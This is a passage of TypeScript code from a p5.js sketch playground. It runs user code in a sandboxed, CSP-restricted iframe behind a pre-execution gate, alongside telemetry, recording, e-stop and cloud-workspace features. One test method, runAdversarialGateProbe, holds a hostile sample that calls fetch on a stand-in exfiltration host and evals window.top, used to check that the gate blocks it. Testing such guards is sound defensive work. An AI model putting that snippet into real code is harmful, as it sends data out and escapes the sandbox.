  setDefaultCode(code: string) {
    this.defaultCode = code;
  }

  getSessionImages(): string[] {
    return this.sessionImages;
  }

  async setCode(code: string, cartridgeId = 'custom') {
    const {code: optimized} = optimizeSketchAutomatically(code);
    this.activeCartridgeId = cartridgeId;
    this.code = optimized;
    this.runCode(optimized);
    await this.renderCodeHighlight(optimized);
  }

  private async renderCodeHighlight(code: string) {
    this.codeSyntax.innerHTML = DOMPurify.sanitize(
      String((await marked.parse('```javascript\n' + code + '\n```')) || ''),
      {FORBID_TAGS: ['style']},
    );
  }

  setChatState(state: ChatState) {
    this.chatState = state;
  }

  runCode(code: string) {
    this.lastError = '';
    this.stopRecordTimer();
    this.isRecording = false;

    // Deterministic Plane-2 Glass-Box Pre-Execution Invariant Gate (fail-closed)
    const verdict = evaluateSketchGuardSpine(code, {
      eStopHalted: this.eStopHalted,
      cartridgeId: this.activeCartridgeId,
    });
    this.gateVerdict = verdict;

    if (!verdict.allowed) {
      this.isRunning = false;
      this.codeNeedsReload = false;
      const blockedHtml = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <style>
    body { margin: 0; height: 100vh; display: flex; align-items: center; justify-content: center; background: #0b0e14; color: #f8fafc; font-family: 'DM Sans', system-ui, sans-serif; }
    .gate-card { max-width: 480px; padding: 22px 24px; border: 1px solid #5c2329; background: #1a1114; border-radius: 10px; }
    .gate-code { font-family: 'JetBrains Mono', monospace; font-size: 12px; color: #fca5a5; margin-bottom: 8px; }
    h2 { margin: 0 0 8px 0; font-size: 16px; }
    p { margin: 0; font-size: 13.5px; color: #cbd5e1; line-height: 1.5; }
  </style>
</head>
<body>
  <div class="gate-card">
    <div class="gate-code">HTTP ${verdict.httpStatus} · ${verdict.ruleId} · BITMASK 0x${verdict.violationBitmask.toString(16).padStart(8, '0')}</div>
    <h2>Execution Halted by Glass-Box Gate</h2>
    <p>${verdict.plainEnglishReason.replace(/</g, '&lt;')}</p>
  </div>
</body>
</html>`;
      this.previewFrame.setAttribute('srcdoc', blockedHtml);
      this.showCaptureToast(`Blocked (${verdict.ruleId})`);
      return;
    }

    const userImagesJson = safeJsonForInlineScript(this.sessionImages);
    const safeCode = code.replace(/<\/script/gi, '<\\/script');

    const htmlContent = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline' https://cdnjs.cloudflare.com; style-src 'unsafe-inline' https://fonts.googleapis.com; font-src https://fonts.gstatic.com data:; img-src data: blob:; media-src data: blob:; connect-src 'none'; object-src 'none'; base-uri 'none';">
  <title>p5.js Sketch</title>
  <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=IBM+Plex+Mono:wght@400;500&family=IBM+Plex+Sans:wght@400;500;600;700&display=swap" />
  <style>
    body { margin: 0; overflow: hidden; display: flex; justify-content: center; align-items: center; height: 100vh; background-color: #0B1219; }
    main { display: flex; justify-content: center; align-items: center; width: 100%; height: 100%; }
    canvas { display: block; }
    .console { position: absolute; bottom: 0; left: 0; width: 100%; background: rgba(11, 18, 25, 0.94); padding: 1em; margin: 0; color: #f87171; font-family: 'IBM Plex Mono', monospace; font-size: 13px; white-space: pre-wrap; }
  </style>
  ${buildHostStorageShimScript()}
  ${buildEnterpriseBridgeScript()}
  ${buildParadigmMathRuntimeScript()}
  <script>
    window.__USER_IMAGES__ = ${userImagesJson};
  <\/script>
  <script>
    (function() {
      var blocked = { devicemotion: 1, deviceorientation: 1, deviceorientationabsolute: 1 };
      var origWinAdd = window.addEventListener.bind(window);
      window.addEventListener = function(type, fn, opts) {
        if (blocked[type]) return;
        return origWinAdd(type, fn, opts);
      };
      try {
        Object.defineProperty(window, 'ondevicemotion', { configurable: true, get: function() { return null; }, set: function() {} });
        Object.defineProperty(window, 'ondeviceorientation', { configurable: true, get: function() { return null; }, set: function() {} });
        Object.defineProperty(window, 'ondeviceorientationabsolute', { configurable: true, get: function() { return null; }, set: function() {} });
      } catch (e) {}
    })();
  <\/script>
  <script src="${PINNED_P5_CDN_URL}" crossorigin="anonymous"><\/script>
  <script>
    (function() {
      var recorder = null;
      var recordedChunks = [];
      var recordStartMs = 0;

      // Silent adaptive performance governor + real frame-time telemetry emitter
      var slowStreak = 0;
      var emaFrameMs = 16.67;
      var dpiClamped = false;

      window.addEventListener('contextmenu', function(e) {
        e.preventDefault();
        parent.postMessage({ __aisContextMenu: true, x: e.clientX, y: e.clientY }, '*');
      });

      window.addEventListener('message', function(event) {
        var d = event.data;
        if (d === 'stop' && typeof noLoop === 'function') {
          noLoop();
        } else if (d === 'resume' && typeof loop === 'function') {
          loop();
        } else if (d && d.__aisLiveTelemetry === true && d.sample) {
          window.__VEKLOM_LIVE_FEED__ = d.sample;
        } else if (d && d.__aisCanvasCmd === 'snapshot') {
          var canvas = document.querySelector('canvas');
          if (!canvas) {
            parent.postMessage({ __aisCanvasError: true, message: 'No canvas ready for snapshot.' }, '*');
            return;
          }
          try {
            var dataUrl = canvas.toDataURL('image/png');
            parent.postMessage({ __aisCanvasSnapshot: true, dataUrl: dataUrl }, '*');
          } catch (err) {
            parent.postMessage({ __aisCanvasError: true, message: 'PNG export failed: ' + err.message }, '*');
          }
        } else if (d && d.__aisCanvasCmd === 'record-start') {
          var canvas = document.querySelector('canvas');
          if (!canvas || typeof canvas.captureStream !== 'function' || typeof MediaRecorder === 'undefined') {
            parent.postMessage({ __aisCanvasError: true, message: 'Video recording is unavailable in this browser.' }, '*');
            return;
          }
          try {
            var stream = canvas.captureStream(60);
            var mime = MediaRecorder.isTypeSupported('video/webm;codecs=vp9')
              ? 'video/webm;codecs=vp9'
              : (MediaRecorder.isTypeSupported('video/webm') ? 'video/webm' : '');
            recorder = mime ? new MediaRecorder(stream, { mimeType: mime }) : new MediaRecorder(stream);
            recordedChunks = [];
            recordStartMs = Date.now();
            recorder.ondataavailable = function(ev) {
              if (ev.data && ev.data.size > 0) recordedChunks.push(ev.data);
            };
            recorder.onstop = function() {
              var blob = new Blob(recordedChunks, { type: recorder.mimeType || 'video/webm' });
              var reader = new FileReader();
              reader.onloadend = function() {
                parent.postMessage({
                  __aisCanvasRecording: true,
                  dataUrl: reader.result,
                  durationSec: (Date.now() - recordStartMs) / 1000
                }, '*');
              };
              reader.readAsDataURL(blob);
            };
            recorder.start(250);
          } catch (err) {
            parent.postMessage({ __aisCanvasError: true, message: 'Recording failed: ' + err.message }, '*');
          }
        } else if (d && d.__aisCanvasCmd === 'record-stop') {
          if (recorder && recorder.state !== 'inactive') {
            recorder.stop();
          }
        }
      }, false);

      setInterval(function() {
        try {
          if (typeof deltaTime === 'number' && typeof frameCount === 'number' && frameCount > 6) {
            emaFrameMs = emaFrameMs * 0.8 + deltaTime * 0.2;
            var measuredFps = typeof frameRate === 'function' ? frameRate() : (1000 / Math.max(1, emaFrameMs));
            parent.postMessage({
              __aisRuntimeMetrics: true,
              fps: measuredFps,
              frameMs: emaFrameMs
            }, '*');
            if (!dpiClamped) {
              if (emaFrameMs > 35) {
                slowStreak++;
                if (slowStreak >= 6 && typeof pixelDensity === 'function' && pixelDensity() > 1) {
                  pixelDensity(1);
                  dpiClamped = true;
                }
              } else {
                slowStreak = Math.max(0, slowStreak - 1);
              }
            }
          }
        } catch (e) {}
      }, 900);
    })();
  <\/script>
</head>
<body>
  <script>
    try {
      p5.disableFriendlyErrors = true;
      ${safeCode}
    } catch (error) {
      console.error("Error in sketch:", error);
      parent.postMessage(JSON.stringify({ message: error.toString() }), '*');
      const pre = document.createElement('pre');
      pre.className = 'console';
      pre.textContent = 'Error: ' + error.message + '\\nCheck the code tab or ask in chat to fix it.';
      document.body.replaceChildren(pre);
    }
  <\/script>
</body>
</html>`;

    this.previewFrame.setAttribute('srcdoc', htmlContent);
    this.codeNeedsReload = false;
    this.isRunning = true;
  }

  runtimeErrorHandler(errorMessage: string) {
    if (this.lastError !== errorMessage) {
      this.addMessage('system-ask', errorMessage);
    }
    this.lastError = errorMessage;
  }

  setInputField(message: string) {
    this.inputMessage = message.trim();
    void this.updateComplete.then(() => this.autoResizeComposer());
  }

  addMessage(role: string, message: string, images: ImageAttachment[] = []) {
    const div = document.createElement('div');
    div.classList.add('turn');
    div.classList.add(`role-${role.trim().toLowerCase()}`);

    const thinkingDetails = document.createElement('details');
    thinkingDetails.classList.add('hidden', 'thinking');
    const summary = document.createElement('summary');
    summary.textContent = 'Thinking...';
    thinkingDetails.append(summary);
    const thinking = document.createElement('div');
    thinkingDetails.append(thinking);
    div.append(thinkingDetails);

    if (images.length > 0) {
      const gallery = document.createElement('div');
      gallery.className = 'message-images';
      for (const img of images) {
        const el = document.createElement('img');
        el.src = img.dataUrl;
        el.alt = img.name;
        el.className = 'message-image-thumb';
        gallery.append(el);
      }
      div.append(gallery);
    }

    const text = document.createElement('div');
    text.className = 'text';
    text.textContent = message;
    div.append(text);

    if (role === 'system-ask') {
      const btn = document.createElement('button');
      btn.textContent = 'Fix automatically';
      div.appendChild(btn);
      btn.addEventListener('click', () => {
        div.removeChild(btn);
        this.sendMessageAction(message, 'SYSTEM');
      });
    }

    this.messages = [...this.messages, div];
    this.scrollToTheEnd();

    return {thinking, text};
  }

  scrollToTheEnd() {
    requestAnimationFrame(() => {
      if (!this.anchor) return;
      this.anchor.scrollIntoView({behavior: 'smooth', block: 'end'});
    });
  }

  private async loadPresetFromGallery(presetId: string) {
    const preset: GenerativeArtPreset | undefined = PRESET_SKETCH_GALLERY.find(
      (p) => p.id === presetId,
    );
    if (!preset) return;
    this.selectedPresetId = preset.id;
    this.addMessage('USER', preset.prompt);
    this.addMessage('ASSISTANT', preset.summary);
    this.codeHasChanged = true;
    await this.setCode(preset.code, preset.id);
    this.showCaptureToast(`Loaded preset: ${preset.label}`);
  }

  private async mountCartridge(cartridge: PocketKnifeCartridge) {
    this.addMessage('USER', `Mount cartridge: ${cartridge.title}`);
    this.addMessage(
      'ASSISTANT',
      `${cartridge.whatItDoes} (${cartridge.rfc8785Digest})`,
    );
    this.codeHasChanged = true;
    await this.setCode(cartridge.code, cartridge.id);
    this.showCaptureToast(`Mounted ${cartridge.title}`);
  }

  private async analyzeHwinfoPayload(
    csvText: string,
    sourceKind: 'real-hwinfo-csv' | 'synthetic-self-test',
    sourceLabel: string,
  ) {
    this.hwinfoBusy = true;
    this.hwinfoStatusMsg =
      sourceKind === 'synthetic-self-test'
        ? 'Running parser self-test against synthetic fixture...'
        : `Analyzing ${sourceLabel}...`;
    try {
      const res = await fetch('/api/hardware/hwinfo/analyze', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({csvText, sourceKind, sourceLabel}),
      });
      const json = await res.json().catch(() => ({}));
      if (!res.ok || !json.report) {
        this.hwinfoStatusMsg =
          json.error || `HWiNFO CSV analysis failed (HTTP ${res.status}).`;
        return;
      }
      this.hwinfoReport = json.report as HwinfoSessionAnalysis;
      this.hwinfoStatusMsg =
        sourceKind === 'synthetic-self-test'
          ? `Self-test parsed ${this.hwinfoReport.sampleCount} synthetic rows (NOT live hardware).`
          : `Analyzed ${this.hwinfoReport.sampleCount} real HWiNFO samples (${this.hwinfoReport.idleSampleCount} idle / ${this.hwinfoReport.workloadSampleCount} load).`;
      this.showCaptureToast(
        sourceKind === 'synthetic-self-test'
          ? 'HWiNFO parser self-test complete (Synthetic)'
          : `Analyzed HWiNFO CSV (${this.hwinfoReport.sampleCount} rows)`,
      );
    } catch (err: any) {
      this.hwinfoStatusMsg = `Analyze request failed: ${err?.message || String(err)}`;
    } finally {
      this.hwinfoBusy = false;
    }
  }

  private async uploadHwinfoCsvAction(file: File | null) {
    if (!file) return;
    try {
      const text = await file.text();
      await this.analyzeHwinfoPayload(text, 'real-hwinfo-csv', file.name || 'HWiNFO.csv');
    } catch (err: any) {
      this.hwinfoStatusMsg = `Could not read CSV file: ${err?.message || String(err)}`;
    }
  }

  private async runHwinfoSelfTestAction() {
    await this.analyzeHwinfoPayload(
      SYNTHETIC_HWINFO_SELF_TEST_CSV,
      'synthetic-self-test',
      'Synthetic Self-Test Fixture (Not Live Hardware)',
    );
  }

  private downloadHwinfoScriptAction() {
    const scriptText = buildWindowsHwinfoProtocolScript();
    const blob = new Blob([scriptText], {type: 'text/plain;charset=utf-8'});
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, 'run-veklom-hwinfo-experiment.ps1', true);
    this.hwinfoStatusMsg =
      'Downloaded run-veklom-hwinfo-experiment.ps1 — run alongside HWiNFO64 Sensors-Only CSV logging on Windows 11.';
    this.showCaptureToast('Downloaded Windows 11 HWiNFO protocol (.ps1)');
  }

  private async launchHwinfoLabCartridge() {
    const cart = getCartridgeById('hwinfo-probook-telemetry');
    if (cart) {
      await this.mountCartridge(cart);
    }
  }

  private formatHwVal(val: number | null, unit: string): string {
    if (val === null || !Number.isFinite(val)) return '—';
    const rounded = Math.abs(val) >= 100 ? Math.round(val) : Number(val.toFixed(1));
    return `${rounded}${unit ? ` ${unit}` : ''}`;
  }

  private formatHwDelta(m: MetricComparison): string {
    if (m.deltaMean === null || !Number.isFinite(m.deltaMean)) return '—';
    const sign = m.deltaMean > 0 ? '+' : '';
    const rounded =
      Math.abs(m.deltaMean) >= 100
        ? Math.round(m.deltaMean)
        : Number(m.deltaMean.toFixed(1));
    return `${sign}${rounded}${m.unit ? ` ${m.unit}` : ''}`;
  }

  private downloadStandaloneHtmlAction() {
    const activeCartridge = getCartridgeById(this.activeCartridgeId);
    const title = activeCartridge
      ? `${activeCartridge.title} — p5.js Standalone`
      : 'Agent In A Box — p5.js Sketch';
    const htmlDoc = buildStandaloneHtmlBundle(this.code, {
      title,
      userImages: this.sessionImages,
      p5CdnUrl: PINNED_P5_CDN_URL,
    });
    const blob = new Blob([htmlDoc], {type: 'text/html;charset=utf-8'});
    const url = URL.createObjectURL(blob);
    triggerFileDownload(url, 'index.html', true);
    this.showCaptureToast('Downloaded standalone index.html');
  }

  private async refreshGovernanceReceipts() {
    try {
      const res = await fetch('/api/governance/receipts');
      if (!res.ok) return;
      const json = await res.json();
      if (typeof json.systemEpoch === 'number') {
        this.systemEpoch = json.systemEpoch;
      }
      if (typeof json.eStopHalted === 'boolean') {
        this.eStopHalted = json.eStopHalted;
      }
      if (Array.isArray(json.receipts)) {
        this.vaaraReceipts = json.receipts;
      }
      if (json.verification?.reason) {
        this.vaaraChainStatus = json.verification.valid
          ? `VERIFIED · ${json.verification.checkedCount} contiguous receipts`
          : `BROKEN · ${json.verification.reason}`;
      }
    } catch {
      // Non-fatal if offline
    }
  }

  private async toggleEStopAction() {
    const nextHalted = !this.eStopHalted;
    try {
      const res = await fetch('/api/e-stop', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          halted: nextHalted,
          commandEpoch: this.systemEpoch + 1,
        }),
      });
      const json = await res.json().catch(() => ({}));
      if (typeof json.systemEpoch === 'number') {
        this.systemEpoch = json.systemEpoch;
      }
    } catch {
      // Enforce local halt fail-closed even if request fails
    }
    this.eStopHalted = nextHalted;
    this.runCode(this.code);
    void this.refreshGovernanceReceipts();
    this.showCaptureToast(
      nextHalted
        ? `Human E-Stop (HTTP 423) Sealed — E_sys=${this.systemEpoch}`
        : `E-Stop Cleared — E_sys=${this.systemEpoch}`,
    );
  }

  private async runStaleEpochReplayProbe() {
    try {
      const res = await fetch('/api/governance/epoch', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          commandEpoch: this.systemEpoch, // Intentionally stale (E_cmd <= E_sys)
          action: 'POLICY_SEAL',
          idempotencyKey: `stale-probe-${Date.now().toString(36)}`,
        }),
      });
      const json = await res.json();
      this.epochProbeMessage = `HTTP ${res.status}: ${json.reason} (${json.executionReceipt?.rfc8785Digest || ''})`;
      void this.refreshGovernanceReceipts();
    } catch (err: any) {
      this.epochProbeMessage = err?.message || 'Epoch probe failed.';
    }
  }

  private runSeqlockBurstBenchmark() {
    const count = 10_000;
    const t0 = performance.now();
    let torn = 0;
    for (let i = 1; i <= count; i++) {
      this.seqlock.publish({
        timestampNs: BigInt(Date.now()) * 1_000_000n + BigInt(i),
        fps: this.liveFps || 60,
        frameMs: this.liveFrameMs || 16.6,
        heapUsedMb: this.hostTelemetry?.memory.heapUsedMb ?? 0,
        rssMb: this.hostTelemetry?.memory.rssMb ?? 0,
        eventLoopLagMs: this.hostTelemetry?.eventLoopLagMs ?? 0,
        systemEpoch: this.systemEpoch,
        packetCount: i,
      });
      const read = this.seqlock.readLatest();
      if (!read.ok) torn += 1;
    }
    const elapsedMs = Math.max(0.05, performance.now() - t0);
    const rate = Math.round((count / elapsedMs) * 1000);
    this.seqlockBurstReport = `${count.toLocaleString()} cycles in ${elapsedMs.toFixed(2)} ms (${rate.toLocaleString()} ops/s · ${torn} torn)`;
  }

  private setAuthorityMode(mode: AuthorityMode) {
    this.authorityMode = mode;
    this.stageMenuOpen = false;
    if (mode === 'watch' && this.selectedTab === SidebarTab.CODE) {
      this.showCaptureToast('Watch Mode active — Code tab locked read-only');
    } else {
      this.showCaptureToast(
        mode === 'watch'
          ? 'Watch Mode (Zone 1–2 Locked) active'
          : 'Studio Mode (Zone 3 Open) active',
      );
    }
  }

  private toggleLeaseTimer() {
    if (this.leaseRunning) {
      this.stopLeaseTimer();
    } else {
      this.leaseRunning = true;
      this.leaseTimerId = window.setInterval(() => {
        this.leaseElapsedSec += 1;
      }, 1000);
    }
  }

  private stopLeaseTimer() {
    this.leaseRunning = false;
    if (this.leaseTimerId !== null) {
      window.clearInterval(this.leaseTimerId);
      this.leaseTimerId = null;
    }
  }

  private resetLeaseTimer() {
    this.stopLeaseTimer();
    this.leaseElapsedSec = 0;
  }

  private formatLeaseCountdown(): string {
    const capSec = this.authorityMode === 'watch' ? 6 * 3600 : 120 * 60;
    const rem = Math.max(0, capSec - this.leaseElapsedSec);
    const hrs = Math.floor(rem / 3600);
    const mins = Math.floor((rem % 3600) / 60);
    const secs = rem % 60;
    return hrs > 0
      ? `${hrs}h ${String(mins).padStart(2, '0')}m ${String(secs).padStart(2, '0')}s`
      : `${String(mins).padStart(2, '0')}m ${String(secs).padStart(2, '0')}s`;
  }

  private handleInkPointerDown(e: PointerEvent) {
    if (!this.inkMode || e.button !== 0) return;
    const svg = e.currentTarget as SVGSVGElement;
    const rect = svg.getBoundingClientRect();
    const x = Math.round(e.clientX - rect.left);
    const y = Math.round(e.clientY - rect.top);
    try {
      svg.setPointerCapture(e.pointerId);
    } catch {
      // Synthetic or unsupported pointer streams can safely draw without capture
    }
    this.activeInkPoints = [[x, y]];
    this.inkStrokes = [
      ...this.inkStrokes,
      {color: this.inkColor, points: `${x},${y}`},
    ];
  }

  private handleInkPointerMove(e: PointerEvent) {
    if (!this.inkMode || !this.activeInkPoints) return;
    const svg = e.currentTarget as SVGSVGElement;
    const rect = svg.getBoundingClientRect();
    const x = Math.round(e.clientX - rect.left);
    const y = Math.round(e.clientY - rect.top);
    const last = this.activeInkPoints[this.activeInkPoints.length - 1];
    if (Math.hypot(x - last[0], y - last[1]) < 3) return;
    this.activeInkPoints.push([x, y]);
    const ptsStr = this.activeInkPoints.map((p) => `${p[0]},${p[1]}`).join(' ');
    const updated = [...this.inkStrokes];
    updated[updated.length - 1] = {color: this.inkColor, points: ptsStr};
    this.inkStrokes = updated;
  }

  private handleInkPointerUp() {
    this.activeInkPoints = null;
  }

  private toggleLocaleAction() {
    this.locale = this.locale === 'en-CA' ? 'fr-CA' : 'en-CA';
    this.stageMenuOpen = false;
    try {
      localStorage.setItem('veklom_locale', this.locale);
    } catch {
      // ignore storage errors
    }
    this.showCaptureToast(
      this.locale === 'fr-CA' ? 'Langue définie sur fr-CA' : 'Language set to en-CA',
    );
  }

  private async triggerPwaInstallAction() {
    this.stageMenuOpen = false;
    if (this.deferredInstallPrompt) {
      await this.deferredInstallPrompt.prompt();
      const {outcome} = await this.deferredInstallPrompt.userChoice;
      if (outcome === 'accepted') {
        this.pwaInstalled = true;
        this.hasInstallPrompt = false;
        this.deferredInstallPrompt = null;
      }
      return;
    }
    if (this.isIOSDevice) {
      this.showIOSInstallGuide = true;
      return;
    }
    this.showCaptureToast(
      'Use browser Install App icon or package via PWABuilder / Tauri v2 MSIX',
    );
  }

  private pushSampleToCanvas(sample: {
    seq: number;
    source: string;
    metric: string;
    value: number;
    unit: string;
    timestampIso: string;
  }) {
    this.liveFeedSampleCount += 1;
    this.liveFeedStatus = `LIVE (${sample.source}) · ${sample.metric}=${sample.value}${sample.unit ? ' ' + sample.unit : ''} · #${this.liveFeedSampleCount}`;
    this.seqlock.publish({
      timestampNs: BigInt(Date.now()) * 1_000_000n,
      fps: this.liveFps || 60,
      frameMs: this.liveFrameMs || 16.6,
      heapUsedMb: sample.value,
      rssMb: this.hostTelemetry?.memory.rssMb ?? 0,
      eventLoopLagMs: this.hostTelemetry?.eventLoopLagMs ?? 0,
      systemEpoch: this.systemEpoch,
      packetCount: this.seqlock.getStats().writes + 1,
    });
    this.previewFrame.contentWindow?.postMessage(
      {__aisLiveTelemetry: true, sample},
      '*',
    );
  }

  private disconnectLiveFeed() {
    if (this.liveEventSource) {
      this.liveEventSource.close();
      this.liveEventSource = null;
    }
    if (this.liveWebSocket) {
      this.liveWebSocket.close();
      this.liveWebSocket = null;
    }
    this.liveFeedConnected = false;
  }

  private connectServerSseFeed() {
    this.disconnectLiveFeed();
    try {
      const es = new EventSource('/api/telemetry/stream');
      this.liveEventSource = es;
      this.liveFeedConnected = true;
      this.liveFeedStatus = 'Connecting to /api/telemetry/stream (SSE)...';
      es.onmessage = (ev) => {
        try {
          const parsed = JSON.parse(ev.data);
          const sample = normalizeTelemetryPacket(
            parsed,
            'veklom-sse-host',
            this.liveFeedSampleCount + 1,
          );
          if (sample) this.pushSampleToCanvas(sample);
        } catch {
          // skip malformed packet
        }
      };
      es.onerror = () => {
        this.liveFeedStatus = 'SSE reconnecting...';
      };
    } catch (err: any) {
      this.liveFeedStatus = err?.message || 'SSE unavailable';
      this.liveFeedConnected = false;
    }
  }

  private async connectExternalTelemetryAction() {
    const raw = this.liveFeedUrl.trim();
    if (!raw) {
      this.connectServerSseFeed();
      return;
    }
    const check = validateExternalEndpointUrl(raw, {allowWss: true});
    if (!check.valid || !check.normalizedUrl) {
      this.liveFeedStatus = `Blocked: ${check.reason}`;
      return;
    }
    this.disconnectLiveFeed();
    if (check.normalizedUrl.startsWith('wss://')) {
      try {
        const ws = new WebSocket(check.normalizedUrl);
        this.liveWebSocket = ws;
        this.liveFeedConnected = true;
        this.liveFeedStatus = `Connecting WebSocket (${new URL(check.normalizedUrl).hostname})...`;
        ws.onmessage = (ev) => {
          try {
            const parsed = JSON.parse(String(ev.data));
            const sample = normalizeTelemetryPacket(
              parsed,
              new URL(check.normalizedUrl!).hostname,
              this.liveFeedSampleCount + 1,
            );
            if (sample) this.pushSampleToCanvas(sample);
          } catch {
            // ignore non-JSON frames
          }
        };
        ws.onerror = () => {
          this.liveFeedStatus = 'WebSocket error — check TLS & CORS on target gateway.';
        };
        ws.onclose = () => {
          this.liveFeedConnected = false;
        };
      } catch (err: any) {
        this.liveFeedStatus = err?.message || 'WebSocket connection failed.';
      }
      return;
    }

    // HTTPS REST probe via SSRF-hardened backend proxy
    try {
      const res = await fetch('/api/connectors/rest-probe', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({url: check.normalizedUrl}),
      });
      const json = await res.json();
      if (!res.ok) {
        this.liveFeedStatus = `Probe error: ${json.error || res.status}`;
        return;
      }
      if (json.sample) {
        this.pushSampleToCanvas(json.sample);
      } else {
        this.liveFeedStatus = `Connected HTTPS (${json.rawPreview?.join(', ') || 'JSON ok'})`;
      }
    } catch (err: any) {
      this.liveFeedStatus = err?.message || 'HTTPS probe failed.';
    }
  }

  private async exportSentinelAuditAction(mode: 'download' | 'push') {
    this.sentinelStatusMsg =
      mode === 'push' ? 'Pushing Vaara DCR batch to Sentinel...' : 'Generating Sentinel DCR JSON...';
    try {
      const res = await fetch('/api/siem/sentinel/export', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          mode,
          locale: this.locale,
          webhookUrl: this.sentinelWebhookUrl.trim() || undefined,
        }),
      });
      const json = await res.json();
      if (!res.ok) {
        this.sentinelStatusMsg = json.error || `HTTP ${res.status}`;
        return;
      }
      if (mode === 'download' && json.batch) {
        const blob = new Blob([JSON.stringify(json.batch, null, 2)], {
          type: 'application/json',
        });
        const url = URL.createObjectURL(blob);
        triggerFileDownload(url, `veklom-sentinel-dcr-${Date.now()}.json`);
        setTimeout(() => URL.revokeObjectURL(url), 1500);
        this.sentinelStatusMsg = `Exported ${json.batch.recordCount} Sentinel DCR records (${json.batch.batchIntegrityHash.slice(0, 18)})`;
        this.showCaptureToast('Downloaded Microsoft Sentinel DCR audit bundle');
      } else {
        this.sentinelStatusMsg = `Delivered ${json.recordCount} records to Sentinel (HTTP ${json.upstreamStatus})`;
      }
    } catch (err: any) {
      this.sentinelStatusMsg = err?.message || 'Sentinel export failed.';
    }
  }

  private async copyWidgetSnippetAction() {
    const snippet = buildWidgetEmbedSnippet({
      origin: window.location.origin,
      cartridge: this.activeCartridgeId || 'factory-floor-twin',
      grid: this.draftingGrid,
      mode: this.authorityMode,
      locale: this.locale,
    });
    try {
      await navigator.clipboard.writeText(snippet);
      this.showCaptureToast('Copied <veklom-agent-box> SDK snippet');
    } catch {
      this.showCaptureToast('SDK ready at /veklom-sdk.js');
    }
  }

  private async signInFirebaseAction() {
    this.cloudStatusMsg = 'Opening Google Sign-In...';
    try {
      await signInWithGoogleAccount(this.locale);
      this.cloudStatusMsg = 'Signed in. Syncing Cloud Workspaces...';
      await this.refreshCloudWorkspaces();
    } catch (err: any) {
      this.cloudStatusMsg = err?.message || 'Sign-in cancelled.';
    }
  }

  private async signOutFirebaseAction() {
    await signOutFirebaseAccount();
    this.cloudStatusMsg = 'Signed out.';
  }

  private async refreshCloudWorkspaces() {
    if (!this.firebaseUser) return;
    try {
      this.cloudWorkspaces = await listUserCloudWorkspaces();
      this.cloudStatusMsg = `${this.cloudWorkspaces.length} cloud workspace(s) synced`;
    } catch (err: any) {
      this.cloudStatusMsg = err?.message || 'Could not load cloud workspaces.';
    }
  }

  private async saveCloudWorkspaceAction(e: Event) {
    e.preventDefault();
    if (!this.firebaseUser) {
      this.cloudStatusMsg = 'Sign in with Google first.';
      return;
    }
    try {
      await saveUserCloudWorkspace({
        title: this.cloudTitleInput.trim() || `VEKLOM ${this.activeCartridgeId || 'Snapshot'}`,
        cartridgeId: this.activeCartridgeId || 'custom',
        code: this.code,
        draftingGrid: this.draftingGrid,
        authorityMode: this.authorityMode,
        locale: this.locale,
        epoch: this.systemEpoch,
      });
      this.cloudTitleInput = '';
      this.showCaptureToast('Saved workspace to Firestore');
      await this.refreshCloudWorkspaces();
    } catch (err: any) {
      this.cloudStatusMsg = err?.message || 'Save failed.';
    }
  }

  private loadCloudWorkspaceAction(ws: CloudWorkspaceRecord) {
    this.activeCartridgeId = ws.cartridgeId;
    this.draftingGrid = ws.draftingGrid;
    this.authorityMode = ws.authorityMode;
    this.locale = ws.locale;
    void this.setCode(ws.code, ws.cartridgeId || 'cloud-workspace');
    this.showCaptureToast(`Loaded Cloud Workspace: ${ws.title}`);
  }

  private async deleteCloudWorkspaceAction(id: string) {
    try {
      await deleteUserCloudWorkspace(id);
      await this.refreshCloudWorkspaces();
    } catch (err: any) {
      this.cloudStatusMsg = err?.message || 'Delete failed.';
    }
  }

  private runAdversarialGateProbe() {
    const hostileSample =
      'function setup(){ fetch("https://exfil.invalid"); eval("window.top"); }';
    this.adversarialProbeResult = evaluateSketchGuardSpine(hostileSample, {
      cartridgeId: 'adversarial-probe',
    });
  }

  private async runMathProofSuiteAction() {
    this.slabRunning = true;
    try {
      const res = await fetch('/api/math-slab/evaluate', {method: 'POST'});
      if (res.ok) {
        const json = await res.json();
        if (Array.isArray(json.checks)) {
          this.slabChecks = json.checks;
          this.showCaptureToast(
            json.passedAll
              ? `Verified ${json.checks.length}/${json.checks.length} formal math proofs`
              : 'Math kernel check flagged an invariant',
          );
          return;
        }
      }
    } catch {
      // Fall back to deterministic local execution if backend unreachable
    } finally {
      this.slabRunning = false;
    }
    this.slabChecks = runMathSlabProofSuite();
  }

  private loadPaperPromptIntoChat(paper: FormalPaperPrimitive) {
    this.selectedTab = SidebarTab.CHAT;
    this.setInputField(paper.starterPrompt);
    this.showCaptureToast(`Loaded arXiv:${paper.arxivId} prompt into Chat`);
  }

  private async createWorkspaceRecordAction(e: Event) {
    e.preventDefault();
    const label = this.newRecLabel.trim();
    const value = Number(this.newRecValue);
    if (!label || !Number.isFinite(value)) {
      this.backendStatusMsg = 'Enter a label and valid number.';
      return;
    }
    try {
      const res = await fetch('/api/workspace/records', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
          label,
          source: this.newRecSource,
          value,
          unit: this.newRecUnit.trim(),
        }),
      });
      const json = await res.json();
      if (!res.ok) {
        this.backendStatusMsg = json.error || `HTTP ${res.status}`;
        return;
      }
      this.newRecLabel = '';
      this.backendStatusMsg = `Saved "${label}" to Express store.`;
      await this.refreshWorkspaceRecords();
      await this.refreshHostTelemetry();
    } catch (err: any) {
      this.backendStatusMsg = err?.message || 'Failed to save record.';
    }
  }

  private async deleteWorkspaceRecordAction(id: string) {
    try {
      const res = await fetch(`/api/workspace/records/${encodeURIComponent(id)}`, {
        method: 'DELETE',
      });
      if (!res.ok) {
        const json = await res.json().catch(() => ({}));
